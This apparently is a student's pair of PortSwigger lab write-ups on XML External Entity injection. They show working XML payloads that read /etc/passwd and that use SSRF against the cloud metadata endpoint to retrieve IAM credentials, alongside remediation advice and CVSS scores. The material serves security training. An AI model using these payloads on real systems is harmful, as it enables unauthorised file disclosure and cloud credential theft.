# XML External Entity (XXE) Injection — Technical Writeups

> Topic requirement: at least 6 labs solved, at least 2 technical writeups. The two writeups below cover file retrieval and SSRF via external entities.

![PortSwigger — all required labs solved](../screenshots/all-labs-solved.png)

---

## Writeup 1 — Exploiting XXE using external entities to retrieve files

**Vulnerability Name:** XML External Entity Injection (local file disclosure)
**Lab:** Exploiting XXE using external entities to retrieve files
**Lab URL:** https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files

### Description
The "Check stock" feature parses an XML request body with a parser that resolves external entities. By defining a `DOCTYPE` with an external entity that points at a local file, the server can be forced to read that file and reflect its contents in the response.

### Steps to Exploit
1. Capture the "Check stock" request `POST /product/stock` carrying an XML body.
2. Add a `DOCTYPE` declaring an external entity `xxe` that references `file:///etc/passwd`.
3. Replace the value of the `productId` element with `&xxe;` so the file contents appear in the response.

### Proof of Concept
**Payload (XML body):**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```
The parser resolves `&xxe;` and the response embeds the contents of `/etc/passwd`.

### Screenshot
![Exploiting XXE to retrieve files — lab solved](../screenshots/xxe.png)

### Impact
- **Arbitrary local file disclosure** (source code, credentials, keys). XXE frequently escalates to SSRF and, in some parsers, remote code execution.

### Recommended Remediation
- Disable DTD/external-entity processing in the XML parser (the single most effective control).
- Prefer less complex data formats (JSON) where possible.

### CVSS
**CVSS v3.1: 7.5 (High)** — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
Unauthenticated network attack disclosing sensitive local files (high confidentiality impact).

---

## Writeup 2 — Exploiting XXE to perform SSRF attacks

**Vulnerability Name:** XML External Entity Injection (SSRF)
**Lab:** Exploiting XXE to perform SSRF attacks
**Lab URL:** https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf-attacks

### Description
The same external-entity weakness allows the entity to point at an internal URL instead of a file. The XML parser fetches that URL server-side, turning XXE into Server-Side Request Forgery against systems only reachable from the server (here, the cloud metadata endpoint).

### Steps to Exploit
1. Capture `POST /product/stock` with its XML body.
2. Declare an external entity referencing the internal metadata endpoint `http://169.254.169.254/`.
3. Reference `&xxe;` in `productId`; iterate the path to reach the IAM credentials endpoint.

### Proof of Concept
**Payload (XML body):**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```
The response reflects the cloud metadata (temporary IAM credentials) returned from the internal-only endpoint.

### Impact
- **Access to internal-only services and cloud metadata** (often yielding temporary cloud credentials), enabling deeper compromise of the infrastructure.

### Recommended Remediation
- Disable external entities/DTDs.
- Block server egress to link-local/metadata ranges and require IMDSv2 (session-token) on cloud instances.

### CVSS
**CVSS v3.1: 8.6 (High)** — `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N`
Unauthenticated SSRF reaching internal resources with a scope change and high confidentiality impact.
